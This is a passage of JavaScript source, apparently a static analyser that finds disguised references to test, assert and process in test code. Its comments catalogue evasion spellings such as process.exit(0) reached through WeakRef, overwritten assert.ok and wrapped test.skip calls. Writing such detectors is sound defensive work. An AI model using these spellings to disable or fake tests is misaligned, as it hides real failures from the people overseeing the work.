      at: /^[+-]?(?:\d[\d_]*(?:\.\d*)?|\.\d+|true|false|null|undefined|NaN|Infinity)$/
          .test(inner.trim()) && sourceText
        ? sourceText.length
        : mapper.body.at +
          Math.max(0, mapper.body.text.indexOf(inner))
    });
    // Round-34: the tag body may select its
    // interpolation by any direct spelling the
    // rest-parameter reader already judged on a
    // direct call — v.pop()/v.shift(),
    // v.slice()[0]/v.concat()[0],
    // Array.prototype.at.call(v, 0), v[0] ?? foo,
    // true ? v[0] : foo, Object(v[0]),
    // v[0].valueOf(), a destructured body (read
    // back to v[0] in mapperParts) — and their
    // immediate compositions, instead of only
    // v[k]/v.at(k). The selection is read
    // compositionally: a decided ternary/logic/
    // comma, Object(...), a .valueOf() tail and a
    // borrowed Array.prototype method all reduce
    // to the argument they select, a plain
    // parameter reduces the same way ((x) => x ??
    // foo, Object(x), x.valueOf()), and the rest
    // array itself, a plain parameter's own
    // property, a shadowed Object/Array/Reflect,
    // and the documented dataflow bound (an alias
    // through a variable/parameter, Proxy,
    // Object.values, callback extraction) refuse.
    // A dropped branch/argument the unwrap would
    // blank must be inert and name no danger root
    // and no parameter, so nothing it could
    // evaluate to is erased.
    const paramNames = new Set(mapper.names);
    if (mapper.restName) paramNames.add(mapper.restName);
    for (const name of mapper.paramIndex.keys()) {
      paramNames.add(name);
    }
    const shadowed = (name) =>
      paramNames.has(name) || isDeclaredName(name);
    const inertDropped = (expr) => {
      const trimmed = expr.trim();
      if (trimmed === '') return true;
      if (/\b(?:test|it|describe|suite|assert|process|require|Object|Reflect|globalThis|global)\b/
          .test(trimmed)) {
        return false;
      }
      for (const name of paramNames) {
        if (new RegExp(
            '(?:^|[^\\w$.]|\\.\\.\\.)' +
            name.replace(/\$/g, '\\$') + '(?![\\w$])')
            .test(trimmed)) {
          return false;
        }
      }
      return isInertExpr({
        text: expr,
        at: expr.includes('${') || !sourceText
          ? mapper.body.at : sourceText.length });
    };
    const stripParens = (expr) => {
      let e = expr.trim();
      while (e[0] === '(' && isWholeWrapped(e)) {
        e = e.slice(1, -1).trim();
      }
      return e;
    };
    const splitLogic = (e) => {
      let depth = 0;
      for (let i = 0; i < e.length - 1; i++) {
        const c = e[i];
        if (c === '(' || c === '[' || c === '{') {
          depth++;
        } else if (c === ')' || c === ']' ||
            c === '}') {
          depth--;
        } else if (depth === 0 &&
            (e.startsWith('??', i) ||
             e.startsWith('||', i) ||
             e.startsWith('&&', i))) {
          return { op: e.slice(i, i + 2),
            left: e.slice(0, i),
            right: e.slice(i + 2) };
        }
      }
      return null;
    };
    const splitTernary = (e) => {
      let depth = 0;
      let question = -1;
      for (let i = 0; i < e.length; i++) {
        const c = e[i];
        if (c === '(' || c === '[' || c === '{') {
          depth++;
        } else if (c === ')' || c === ']' ||
            c === '}') {
          depth--;
        } else if (depth === 0 && c === '?' &&
            e[i + 1] !== '.' && e[i + 1] !== '?' &&
            e[i - 1] !== '?') {
          question = i;
          break;
        }
      }
      if (question === -1) return null;
      let nested = 0;
      depth = 0;
      for (let i = question + 1; i < e.length; i++) {
        const c = e[i];
        if (c === '(' || c === '[' || c === '{') {
          depth++;
        } else if (c === ')' || c === ']' ||
            c === '}') {
          depth--;
        } else if (depth === 0 && c === '?' &&
            e[i + 1] !== '.' && e[i + 1] !== '?' &&
            e[i - 1] !== '?') {
          nested++;
        } else if (depth === 0 && c === ':') {
          if (nested === 0) {
            return { cond: e.slice(0, question),
              yes: e.slice(question + 1, i),
              no: e.slice(i + 1) };
          }
          nested--;
        }
      }
      return null;
    };
    const literalTruth = (expr) => {
      const e = stripParens(expr);
      if (e === 'true') return true;
      if (e === 'false' || e === 'null' ||
          e === 'undefined') {
        return false;
      }
      if (/^[+-]?(?:\d+(?:\.\d*)?|\.\d+)$/.test(e)) {
        return Number(e) !== 0;
      }
      const negated = /^!\s*([\s\S]*)$/.exec(e);
      if (negated) {
        const inner = literalTruth(negated[1]);
        return inner === null ? null : !inner;
      }
      return null;
    };
    const nullishLiteral = (expr) => {
      const e = stripParens(expr);
      return e === 'null' || e === 'undefined';
    };
    const sameSel = (a, b) => Boolean(a && b &&
      a.index === b.index && a.fromEnd === b.fromEnd);
    const argsOf = (inner) => {
      if (inner.trim() === '') return [];
      const args = splitParts(inner, 0)
        .map((entry) => entry.text);
      while (args.length > 0 &&
          args[args.length - 1].trim() === '') {
        args.pop();
      }
      return args;
    };
    // An array derived from the rest array (or
    // arguments): { offset, reversed } reads
    // element k at offset + k, or from the end
    // when reversed; { tail } reads element k at
    // tail - k from the end (a negative slice).
    const elementAt = (desc, k) => {
      if (!desc || k === null || k === undefined) {
        return null;
      }
      if (desc.tail !== undefined) {
        if (k >= 0) {
          return desc.tail - k > 0
            ? { index: null, fromEnd: desc.tail - k }
            : null;
        }
        return -k <= desc.tail
          ? { index: null, fromEnd: -k } : null;
      }
      if (k >= 0) {
        return desc.reversed
          ? { index: null, fromEnd: k + 1 }
          : { index: desc.offset + k, fromEnd: null };
      }
      return desc.reversed
        ? { index: desc.offset - k - 1, fromEnd: null }
        : { index: null, fromEnd: -k };
    };
    const applyArrayMethod = (desc, method, args,
        viaProto) => {
      if (!desc || (desc.noMethods && !viaProto)) {
        return null;
      }
      if (method === 'slice') {
        if (desc.reversed || desc.tail !== undefined ||
            args.length > 2) {
          return null;
        }
        const start = args.length > 0
          ? literalInteger(indexPart(args[0]), 0)
          : 0;
        if (start === undefined) return null;
        if (args.length > 1 &&
            literalInteger(indexPart(args[1]),
              undefined) === undefined &&
            !nullishLiteral(args[1])) {
          return null;
        }
        return start >= 0
          ? { offset: desc.offset + start,
              reversed: false }
          : { tail: -start };
      }
      if (method === 'concat' || method === 'flat') {
        const ok = args.every((arg) => {
          const trimmed = arg.trim();
          return trimmed === '' ||
            /^\[\s*\]$/.test(trimmed) ||
            literalTruth(trimmed) !== null ||
            nullishLiteral(trimmed);
        });
        return ok ? desc : null;
      }
      if (method === 'reverse' ||
          method === 'toReversed') {
        if (args.length !== 0 ||
            desc.tail !== undefined) {
          return null;
        }
        return { offset: desc.offset,
          reversed: !desc.reversed };
      }
      return null;
    };
    const protoCall = (e) => {
      const m = /^(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Array\s*(?:\?\.\s*|\.\s*)prototype\s*(?:\?\.\s*|\.\s*)(at|pop|shift|slice|concat|flat|reverse|toReversed)\s*(?:\?\.\s*|\.\s*)(call|apply)\s*(?:\?\.\s*)?\(([\s\S]*)\)$/
        .exec(e);
      if (!m) return null;
      if (!m[1] && shadowed('Array')) return null;
      const args = argsOf(m[4]);
      if (args.length === 0) return null;
      let callArgs;
      if (m[3] === 'call') {
        callArgs = args.slice(1);
      } else {
        if (args.length < 2) {
          callArgs = [];
        } else {
          const list = stripParens(args[1]);
          if (!/^\[[\s\S]*\]$/.test(list) ||
              !args.slice(2).every(inertDropped)) {
            return null;
          }
          callArgs = argsOf(list.slice(1, -1));
        }
      }
      return { method: m[2], base: args[0], callArgs };
    };
    const arrayExpr = (expr, depth) => {
      if ((depth || 0) > 8) return null;
      const e = stripParens(expr);
      if (mapper.restName && e === mapper.restName) {
        return { offset: mapper.restIndex,
          reversed: false };
      }
      if (e === 'arguments' && mapper.isFunction &&
          !paramNames.has('arguments')) {
        // Array-like only: arguments[k] selects,
        // arguments.pop() throws; a borrowed
        // Array.prototype method still works.
        return { offset: 0, reversed: false,
          noMethods: true };
      }
      const spread =
        /^\[\s*\.\.\.\s*([A-Za-z_$][\w$]*)\s*\]$/
          .exec(e);
      if (spread) {
        const desc = arrayExpr(spread[1], depth + 1);
        return desc
          ? { offset: desc.offset,
              reversed: desc.reversed,
              tail: desc.tail } : null;
      }
      const proto = protoCall(e);
      if (proto) {
        return applyArrayMethod(
          arrayExpr(proto.base, depth + 1),
          proto.method, proto.callArgs, true);
      }
      const from = /^(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Array\s*(?:\?\.\s*|\.\s*)from\s*(?:\?\.\s*)?\(([\s\S]*)\)$/
        .exec(e);
      if (from) {
        if (!from[1] && shadowed('Array')) return null;
        const args = argsOf(from[2]);
        const desc = args.length === 1
          ? arrayExpr(args[0], depth + 1) : null;
        return desc
          ? { offset: desc.offset,
              reversed: desc.reversed,
              tail: desc.tail } : null;
      }
      const object = /^(?:new\s+)?(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Object\s*(?:\?\.\s*)?\(([\s\S]*)\)$/
        .exec(e);
      if (object) {
        if (!object[1] && shadowed('Object')) {
          return null;
        }
        const args = argsOf(object[2]);
        return args.length >= 1 &&
            args.slice(1).every(inertDropped)
          ? arrayExpr(args[0], depth + 1) : null;
      }
      const tail = /^([\s\S]+)(?:\?\.\s*|\.\s*)(slice|concat|flat|reverse|toReversed|valueOf)\s*(?:\?\.\s*)?\(([^()]*)\)$/
        .exec(e);
      if (tail) {
        const desc = arrayExpr(tail[1], depth + 1);
        if (!desc) return null;
        if (tail[2] === 'valueOf') {
          return argsOf(tail[3]).every(inertDropped)
            ? desc : null;
        }
        return applyArrayMethod(desc, tail[2],
          argsOf(tail[3]));
      }
      return null;
    };
    const select = (expr, depth) => {
      if ((depth || 0) > 8) return null;
      const e = stripParens(expr);
      if (e === '') return null;
      const ternary = splitTernary(e);
      if (ternary) {
        const truth = literalTruth(ternary.cond);
        if (truth === true &&
            (inertDropped(ternary.no) ||
             sameSel(select(ternary.yes, depth + 1),
               select(ternary.no, depth + 1)))) {
          return select(ternary.yes, depth + 1);
        }
        if (truth === false &&
            (inertDropped(ternary.yes) ||
             sameSel(select(ternary.yes, depth + 1),
               select(ternary.no, depth + 1)))) {
          return select(ternary.no, depth + 1);
        }
        const condSel = select(ternary.cond, depth + 1);
        if (condSel && inertDropped(ternary.no) &&
            sameSel(condSel,
              select(ternary.yes, depth + 1))) {
          return condSel;
        }
        return null;
      }
      const logic = splitLogic(e);
      if (logic) {
        if (logic.op === '&&') {
          if (literalTruth(logic.left) === true) {
            return select(logic.right, depth + 1);
          }
          const left = select(logic.left, depth + 1);
          return left && sameSel(left,
              select(logic.right, depth + 1))
            ? left : null;
        }
        const left = select(logic.left, depth + 1);
        if (left && (inertDropped(logic.right) ||
            sameSel(left,
              select(logic.right, depth + 1)))) {
          return left;
        }
        if (logic.op === '||' &&
            literalTruth(logic.left) === false) {
          return select(logic.right, depth + 1);
        }
        if (logic.op === '??' &&
            nullishLiteral(logic.left)) {
          return select(logic.right, depth + 1);
        }
        return null;
      }
      const comma = splitParts(e, 0);
      if (comma.length > 1) {
        const last = comma[comma.length - 1].text;
        return comma.slice(0, -1).every((entry) =>
            inertDropped(entry.text))
          ? select(last, depth + 1) : null;
      }
      const valueOfCall = /^([\s\S]+)(?:\?\.\s*|\.\s*)valueOf\s*(?:\?\.\s*|\.\s*)(call|apply)\s*(?:\?\.\s*)?\(([\s\S]*)\)$/
        .exec(e);
      if (valueOfCall) {
        const args = argsOf(valueOfCall[3]);
        if (args.length === 0 ||
            !args.slice(1).every(inertDropped)) {
          return null;
        }
        return select(args[0], depth + 1);
      }
      const valueOf = /^([\s\S]+)(?:\?\.\s*|\.\s*)valueOf\s*(?:\?\.\s*)?\(([^()]*)\)$/
        .exec(e);
      if (valueOf &&
          argsOf(valueOf[2]).every(inertDropped)) {
        return select(valueOf[1], depth + 1);
      }
      const proto = protoCall(e);
      if (proto) {
        const desc = arrayExpr(proto.base, depth + 1);
        if (!desc) return null;
        if (proto.method === 'at') {
          const k = proto.callArgs.length > 0
            ? literalInteger(
                indexPart(proto.callArgs[0]), 0)
            : 0;
          return k === undefined ||
              !proto.callArgs.slice(1)
                .every(inertDropped)
            ? null : elementAt(desc, k);
        }
        if (proto.method === 'pop' ||
            proto.method === 'shift') {
          if (!proto.callArgs.every(inertDropped)) {
            return null;
          }
          return elementAt(desc,
            proto.method === 'pop' ? -1 : 0);
        }
        return null;
      }
      const reflectGet = /^(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Reflect\s*(?:\?\.\s*|\.\s*)get\s*(?:\?\.\s*)?\(([\s\S]*)\)$/
        .exec(e);
      if (reflectGet) {
        if (!reflectGet[1] && shadowed('Reflect')) {
          return null;
        }
        const args = argsOf(reflectGet[2]);
        if (args.length < 2 ||
            !args.slice(2).every(inertDropped)) {
          return null;
        }
        const desc = arrayExpr(args[0], depth + 1);
        const k = literalIndex(indexPart(args[1]));
        return desc && k !== null
          ? elementAt(desc, k) : null;
      }
      const object = /^(?:new\s+)?(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Object\s*(?:\?\.\s*)?\(([\s\S]*)\)$/
        .exec(e);
      if (object) {
        if (!object[1] && shadowed('Object')) {
          return null;
        }
        const args = argsOf(object[2]);
        return args.length >= 1 &&
            args.slice(1).every(inertDropped)
          ? select(args[0], depth + 1) : null;
      }
      const bracket =
        /^([\s\S]+?)\s*(?:\?\.\s*)?\[([^\]]*)\]$/
          .exec(e);
      if (bracket) {
        const desc = arrayExpr(bracket[1], depth + 1);
        const k = literalIndex(indexPart(bracket[2]));
        if (desc && k !== null) {
          return elementAt(desc, k);
        }
      }
      const method = /^([\s\S]+)(?:\?\.\s*|\.\s*)(at|pop|shift)\s*(?:\?\.\s*)?\(([^()]*)\)$/
        .exec(e);
      if (method) {
        const desc = arrayExpr(method[1], depth + 1);
        if (!desc || desc.noMethods) return null;
        const args = argsOf(method[3]);
        if (method[2] === 'at') {
          const k = args.length > 0
            ? literalInteger(indexPart(args[0]), 0)
            : 0;
          return k === undefined ||
              !args.slice(1).every(inertDropped)
            ? null : elementAt(desc, k);
        }
        return args.every(inertDropped)
          ? elementAt(desc,
              method[2] === 'pop' ? -1 : 0)
          : null;
      }
      if (mapper.paramIndex.has(e)) {
        return { index: mapper.paramIndex.get(e),
          fromEnd: null };
      }
      return null;
    };
    const picked = select(mapper.body.text, 0);
    if (!picked) return null;
    return { index: picked.index,
      fromEnd: picked.fromEnd, async: mapper.async };
  };
  const literalKeyMapper = (part) => {
    const mapper = mapperParts(part);
    if (!mapper) return null;
    const scalar = literalScalar(mapper.body);
    if (!scalar) return null;
    return scalar.kind === 'bigint'
      ? String(BigInt(scalar.value))
      : String(scalar.value);
  };
  const containerEdit = (at, matches) => {
    if (at > 0 && /[\w$]/.test(text[at - 1])) return null;
    const prev = prevInfo(at);
    if (prev.char === '.' ||
        (prev.word && !PREV_ALLOW.has(prev.word)) ||
        prev.word === 'new' || prev.word === 'delete') {
      return null;
    }
    const rest = text.slice(at, at + 64);
    const objectHead =
      /^(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Object(?![\w$])/
        .exec(rest);
    const mapHead =
      /^new\s+(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Map(?![\w$])/
        .exec(rest) ||
      /^(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Map(?![\w$])/
        .exec(rest);
    if (!objectHead && !mapHead) return null;
    if (objectHead && !objectHead[1] &&
        isDeclaredName('Object')) {
      return null;
    }
    if (mapHead && !mapHead[1] && isDeclaredName('Map')) {
      return null;
    }
    let call;
    let form;
    if (mapHead && /^new\s+/.test(mapHead[0])) {
      form = 'map';
      call = callArgsAfter(at + mapHead[0].length,
        matches);
    } else if (mapHead && !objectHead) {
      const member = memberNameAfter(
        at + mapHead[0].length, matches);
      if (!member || member.name !== 'groupBy') {
        return null;
      }
      form = 'mapGroupBy';
      const extracted = extractionCallArgs(member.end,
        matches);
      call = extracted && extracted.call;
      if (call) call.args = extracted.args;
    } else {
      const member = memberNameAfter(
        at + objectHead[0].length, matches);
      if (!member || !['assign', 'fromEntries',
          'freeze', 'seal', 'preventExtensions',
          'create', 'setPrototypeOf', 'defineProperty',
          'defineProperties', 'getPrototypeOf',
          'groupBy']
          .includes(member.name)) {
        return null;
      }
      form = member.name;
      const extracted = extractionCallArgs(member.end,
        matches);
      call = extracted && extracted.call;
      if (call) call.args = extracted.args;
    }
    if (!call || call.close - at > 2000) return null;
    // A spread array-literal argument list
    // (Object.assign(...[[],[test]])[0]) is the
    // argument list it spells.
    const expandCallArgs = (args) => {
      const out = [];
      for (const arg of args) {
        const trimmed = arg.text.trim();
        if (/^\.\.\./.test(trimmed)) {
          const lead = arg.text.length -
            arg.text.trimStart().length;
          const container = literalContainer({
            text: arg.text.slice(lead + 3),
            at: arg.at + lead + 3
          });
          const parts = container &&
            container.kind === 'array' &&
            expandParts(container.parts, 0);
          if (!parts) return null;
          out.push(...parts);
        } else {
          out.push(arg);
        }
      }
      return out;
    };
    call.args = expandCallArgs(call.args);
    if (!call.args) return null;
    // No selection after the call, no unwrap: a plain
    // Object.assign(…) statement is read by the scans
    // exactly as spelled.
    if (!/^\s*(?:\?\.\s*|\.\s*[A-Za-z_$]|\[)/
        .test(text.slice(call.end, call.end + 16))) {
      return null;
    }
    const extraArgEntries = (args) => args.map((arg) => ({
      key: undefined, value: null,
      inert: isInertExpr(arg), keyInert: true
    }));
    const selectionMember = memberNameAfter(call.end,
      matches);
    const selectionKey = selectionMember
      ? selectionMember.name : undefined;
    if (form === 'groupBy' || form === 'mapGroupBy') {
      if (call.args.length < 2 ||
          !call.args.slice(2).every((arg) =>
            isInertExpr(arg))) {
        return null;
      }
      const key = literalKeyMapper(call.args[1]);
      const iterable = literalIterableParts(
        call.args[0], 0);
      if (key === null || !iterable ||
          !iterable.extras.every((extra) =>
            isInertExpr(extra))) {
        return null;
      }
      let cursor;
      if (form === 'groupBy') {
        if (!selectionMember ||
            selectionMember.name !== key) {
          return null;
        }
        cursor = selectionMember.end;
      } else {
        if (!selectionMember ||
            selectionMember.name !== 'get') {
          return null;
        }
        const getCall = callArgsAfter(
          selectionMember.end, matches);
        if (!getCall || getCall.args.length !== 1) {
          return null;
        }
        const getScalar = literalScalar(
          getCall.args[0]);
        if (!getScalar ||
            String(getScalar.value) !== key) {
          return null;
        }
        cursor = getCall.end;
      }
      const ext = extractionAfter(cursor, matches);
      if (!ext) return null;
      const span = ext.pick(iterable.parts);
      const chained = chainPairSpan(span, ext.end,
        matches);
      if (!chained.span ||
          !elementsInert(iterable.parts,
            chained.span, 0)) {
        return null;
      }
      return editKeeping(at, chained.end,
        chained.span);
    }
    if (form === 'map') {
      const member = memberNameAfter(call.end, matches);
      if (!member || member.name !== 'get') return null;
      const getCall = callArgsAfter(member.end, matches);
      if (!getCall) return null;
      getCall.args = expandCallArgs(getCall.args);
      if (!getCall.args || getCall.args.length > 1) {
        return null;
      }
      const getScalar = getCall.args.length === 0
        ? { kind: 'undefined', value: undefined }
        : literalScalar(getCall.args[0]);
      if (!getScalar || call.args.length === 0) {
        return null;
      }
      const pairs = pairEntries(call.args[0], matches);
      if (!pairs) return null;
      const encode = (scalar) => scalar.kind === 'number'
        ? 'number:' + (Number.isNaN(scalar.value)
            ? 'NaN' : String(scalar.value + 0))
        : scalar.kind + ':' + String(scalar.value);
      const entries = pairs.map((pair) => ({
        key: encode(pair.keyScalar), value: pair.value,
        inert: pair.inert, keyInert: true
      }));
      const merged = mergeContainerEntries([
        entries, extraArgEntries(call.args.slice(1))
      ]);
      if (!merged) return null;
      return selectedContainerEdit(at, getCall.end,
        merged.byKey.get(encode(getScalar)), merged.all);
    }
    if (form === 'fromEntries') {
      if (call.args.length === 0) return null;
      const pairs = pairEntries(call.args[0], matches);
      if (!pairs) return null;
      const entries = pairs.map((pair) => ({
        key: pair.keyScalar.kind === 'bigint'
          ? String(BigInt(pair.keyScalar.value))
          : String(pair.keyScalar.value),
        value: pair.value, inert: pair.inert,
        keyInert: true
      }));
      const merged = mergeContainerEntries([
        entries, extraArgEntries(call.args.slice(1))
      ]);
      if (!merged) return null;
      return keySelectionEdit(at, call.end, matches,
        merged);
    }
    // Round-29/30 متوسط: identity through a
    // literal prototype — Object.create({m(){return
    // test;}}).m(), Object.setPrototypeOf({},
    // {m(){return test;}}).m(), and the round-30
    // sisters: descriptors defining the identity
    // (create(Object.prototype, {m: {value: () =>
    // test}}), defineProperty({}, 'm', {value: () =>
    // test}), defineProperties/assign on
    // C.prototype selected in place), an instance
    // prototype (setPrototypeOf(new (class{}), {…}),
    // create((class{…}).prototype),
    // getPrototypeOf(new (class{…}))). The entry
    // lists merge prototype under own exactly as
    // the runtime selects; a non-literal
    // prototype/target/descriptor refuses.
    if (form === 'create' ||
        form === 'setPrototypeOf' ||
        form === 'defineProperty' ||
        form === 'defineProperties' ||
        form === 'getPrototypeOf') {
      let entryLists = null;
      if (form === 'create') {
        if (call.args.length === 0) return null;
        const protoEntries = targetEntriesFor(
          call.args[0], at, matches, selectionKey);
        if (!protoEntries) return null;
        entryLists = [protoEntries];
        if (call.args.length > 1) {
          const defined = descriptorEntries(
            call.args[1]);
          if (!defined) return null;
          entryLists.push(defined);
          entryLists.push(
            extraArgEntries(call.args.slice(2)));
        }
      } else if (form === 'setPrototypeOf') {
        if (call.args.length < 2) return null;
        const protoEntries = targetEntriesFor(
          call.args[1], at, matches, selectionKey);
        const ownEntries = ownEntriesFor(
          call.args[0], at, matches, selectionKey);
        if (!protoEntries || !ownEntries) return null;
        entryLists = [protoEntries, ownEntries,
          extraArgEntries(call.args.slice(2))];
      } else if (form === 'defineProperty') {
        if (call.args.length < 3) return null;
        const keyScalar = literalScalar(call.args[1]);
        if (!keyScalar) return null;
        const targetEntries = targetEntriesFor(
          call.args[0], at, matches, selectionKey);
        const defined = descriptorEntry(
          keyScalar.kind === 'bigint'
            ? String(BigInt(keyScalar.value))
            : String(keyScalar.value),
          call.args[2]);
        if (!targetEntries || !defined) return null;
        entryLists = [targetEntries, [defined],
          extraArgEntries(call.args.slice(3))];
      } else if (form === 'defineProperties') {
        if (call.args.length < 2) return null;
        const targetEntries = targetEntriesFor(
          call.args[0], at, matches, selectionKey);
        const defined = descriptorEntries(
          call.args[1]);
        if (!targetEntries || !defined) return null;
        entryLists = [targetEntries, defined,
          extraArgEntries(call.args.slice(2))];
      } else {
        if (call.args.length === 0) return null;
        const arg = call.args[0];
        const container = literalContainer(arg);
        let protoEntries = null;
        if (container && container.kind === 'object') {
          const proto = container.entries.find(
            (entry) => entry.protoCandidate);
          if (!proto) {
            protoEntries = [];
          } else {
            const inner = literalContainer(proto.value);
            protoEntries = inner &&
                inner.kind === 'object'
              ? withProtoEntries(inner.entries)
              : [{ key: undefined,
                  protoValue: proto.value, value: null,
                  inert: isInertExpr(proto.value),
                  keyInert: true }];
          }
        } else {
          const classPart = classPartInfo(arg, matches);
          if (classPart &&
              classPart.kind === 'instance') {
            const { chain, unresolved } = classChain(
              classPart.info, classPart.declared,
              matches);
            if (chain.some((entry) =>
                (entry.info.hasConstructor &&
                 !(entry.info.ctor &&
                   entry.info.ctor.modelled)) ||
                (entry.info.ctor &&
                 entry.info.ctor.returnEntries))) {
              return null;
            }
            if (classPart.declared &&
                selectionKey !== undefined &&
                !classDeclUseOk(classPart.info,
                  selectionKey, at, false, matches)) {
              return null;
            }
            protoEntries = classProtoEntries(
              classPart.info, classPart.declared, at,
              matches);
            void unresolved;
          } else if (classPart &&
              classPart.kind === 'prototype') {
            protoEntries = classProtoEntries(
              classPart.info, classPart.declared, at,
              matches, 1);
          } else {
            // Object.getPrototypeOf(Object.create(
            // proto)) is the proto object itself.
            const trimmed = arg.text.trim();
            const objectHead =
              /^(?:(globalThis|global)\s*(?:\?\.\s*|\.\s*))?Object(?![\w$])/
                .exec(trimmed);
            if (!objectHead) return null;
            const lead = arg.text.length -
              arg.text.trimStart().length;
            const member = memberNameAfter(
              arg.at + lead + objectHead[0].length,
              matches);
            if (!member || member.name !== 'create') {
              return null;
            }
            const createCall = callArgsAfter(
              member.end, matches);
            if (!createCall ||
                createCall.args.length === 0 ||
                createCall.end !== arg.at +
                  arg.text.trimEnd().length) {
              return null;
            }
            protoEntries = targetEntriesFor(
              createCall.args[0], at, matches,
              selectionKey);
          }
        }
        if (!protoEntries) return null;
        entryLists = [protoEntries,
          extraArgEntries(call.args.slice(1))];
      }
      const merged = mergeContainerEntries(entryLists);
      if (!merged) return null;
      return keySelectionEdit(at, call.end, matches,
        merged);
    }
    // Object.assign(target, ...sources) into a literal
    // target, from literal sources; freeze/seal/
    // preventExtensions return the literal target
    // itself, selected from the same way.
    if (call.args.length === 0) return null;
    const target = literalContainer(call.args[0]);
    const targetRead = target &&
      containerEntries(target, 0);
    const targetEntries = targetRead
      ? (target.kind === 'array'
          ? targetRead.entries
          : withProtoEntries(target.entries))
      : targetEntriesFor(call.args[0], at, matches,
          selectionKey);
    if (!targetEntries) return null;
    const entryLists = [targetEntries];
    if (form !== 'assign') {
      entryLists.push(
        extraArgEntries(call.args.slice(1)));
    }
    for (const sourceArg of form === 'assign'
        ? call.args.slice(1) : []) {
      const scalar = literalScalar(sourceArg);
      if (scalar && (scalar.kind === 'null' ||
          scalar.kind === 'undefined' ||
          scalar.kind === 'number' ||
          scalar.kind === 'boolean')) {
        continue; // no own enumerable entries to copy
      }
      if (scalar && scalar.kind === 'string') {
        entryLists.push([...scalar.value].map((ch, i) => ({
          key: String(i),
          value: { text: '0', at: sourceArg.at,
            replacementChar: '0' },
          inert: true, keyInert: true
        })));
        continue;
      }
      const source = literalContainer(sourceArg);
      const read = source && containerEntries(source, 0);
      if (read) {
        // Assign copies own enumerable entries: a
        // source __proto__ literal entry is the
        // prototype setter, never copied — but an
        // own method keeps it as its super home.
        if (!withProtoEntries(read.entries)) {
          return null;
        }
        entryLists.push(read.entries.filter(
          (entry) => !entry.protoCandidate));
        continue;
      }
      const sourcePart = classPartInfo(sourceArg,
        matches);
      if (!sourcePart ||
          sourcePart.kind !== 'instance') {
        return null;
      }
      const own = classOwnEntries(sourcePart.info,
        sourcePart.declared, at, matches);
      if (!own) return null;
      entryLists.push(own);
    }
    const merged = mergeContainerEntries(entryLists);
    if (!merged) return null;
    if (target && target.kind === 'array') {
      // A length entry truncates/extends the array in
      // an order this merge does not model; refuse.
      if (merged.byKey.has('length')) return null;
      const ext = extractionAfter(call.end, matches);
      if (ext) {
        let length = targetRead.arrayLength || 0;
        for (const key of merged.byKey.keys()) {
          if (/^(0|[1-9]\d*)$/.test(key)) {
            length = Math.max(length, Number(key) + 1);
          }
        }
        if (length > 1000) return null;
        const parts = Array.from({ length },
          () => ({ text: '', at }));
        for (const [key, entry] of merged.byKey) {
          if (/^(0|[1-9]\d*)$/.test(key) && entry.value) {
            parts[Number(key)] = entry.value;
          }
        }
        const span = ext.pick(parts);
        if (!span) return null;
        for (const entry of merged.all) {
          const contains = entry.value &&
            span.start >= entry.value.at &&
            span.start < entry.value.at +
              entry.value.text.length;
          if (!contains && !entry.inert) return null;
        }
        const edit = { start: at, end: ext.end,
          keepStart: span.start, keepEnd: span.end };
        if (span.replacements) {
          edit.replacements = span.replacements;
        } else if (span.wrap) {
          edit.replacements = [
            { at, char: '(' }, { at: ext.end - 1, char: ')' }
          ];
        }
        return edit;
      }
    }
    return keySelectionEdit(at, call.end, matches, merged);
  };
  // Round-27 متوسط: literal-iterator extraction and
  // literal identity — the sisters round 26 left:
  // spreading/Array.from-ing a literal iterator
  // ([...new Set([test])][0], Array.from(new
  // Set([test]))[0], [...[test].values()][0],
  // [...new Map([[0,test]]).values()][0],
  // [...[test].entries()][0][1],
  // new Map([[0,test]]).entries().next().value[1]),
  // spreading an array literal into an object
  // (({ ...[test] })[0], judged in objectEdit
  // above), and identity spellings that return the
  // receiver itself (test.valueOf(), (()=>test)(),
  // (function(){return test;})(), a tagged-template
  // tag (()=>test)`x`, new WeakRef(test).deref(),
  // (function*(){yield test;})().next().value).
  // The assert/process/Reflect kin lagged the
  // test.skip path in exactly these forms
  // (new Set([assert]).values().next().value.ok =
  // …, new WeakRef(process).deref().exit(0), the
  // generator and for-of forms), so the unwrap is
  // receiver-general here, never skip-only: every
  // form unwraps to the value it evaluates to and
  // the scans below judge that value exactly as
  // spelled bare. A generic receiver unwraps to
  // itself ([...new Set([foo])][0].ok(1),
  // foo.valueOf().ok(1), (()=>foo)().ok(1),
  // new WeakRef(foo).deref().ok(1) stay green), a
  // selection landing on another element, a hole
  // or the entries index half stays green, and
  // the documented dataflow bound is unchanged:
  // a renamed/parameter/Proxy carrier, callback
  // extraction (find/filter/map/flatMap/forEach,
  // Array.from('x', () => test), a function
  // parameter) and Object.values/entries/keys are
  // not literal iterators here and stay unflagged.
  let matchesCacheText = null;
  let matchesCache = null;
  const getMatches = () => {
    if (matchesCacheText !== text) {
      matchesCacheText = text;
      matchesCache = matchMap();
    }
    return matchesCache;
  };
  const syntheticPart = (at) => ({
    text: '0', at, replacementChar: '0'
  });
  const pairPart = (keyPart, valuePart) => ({
    text: valuePart.text, at: valuePart.at,
    pairParts: [keyPart, valuePart]
  });
  // The [key, value] pairs of a Map argument, later
  // entries overriding earlier ones at the first
  // key's position, as the runtime builds it.
  const mapPairList = (argPart) => {
    const pairs = pairEntries(argPart, getMatches());
    if (!pairs) return null;
    const encode = (scalar) => scalar.kind === 'number'
      ? 'number:' + (Number.isNaN(scalar.value)
          ? 'NaN' : String(scalar.value + 0))
      : scalar.kind + ':' + String(scalar.value);
    const order = [];
    const byKey = new Map();
    const extras = [];
    for (const pair of pairs) {
      const key = encode(pair.keyScalar);
      if (byKey.has(key)) {
        extras.push(byKey.get(key).value);
        byKey.get(key).value = pair.value;
        byKey.get(key).inert = pair.inert;
      } else {
        const entry = { keyScalar: pair.keyScalar,
          value: pair.value, inert: pair.inert };
        byKey.set(key, entry);
        order.push(entry);
      }
    }
    return { pairs: order, extras };
  };
  const dedupSetParts = (parts) => {
    const seen = new Set();
    const kept = [];
    const extras = [];
    for (const part of parts) {
      const scalar = part.pairParts
        ? null : literalScalar(part);
      const key = part.pairParts ? null
        : scalar
          ? scalar.kind + ':' + String(scalar.value)
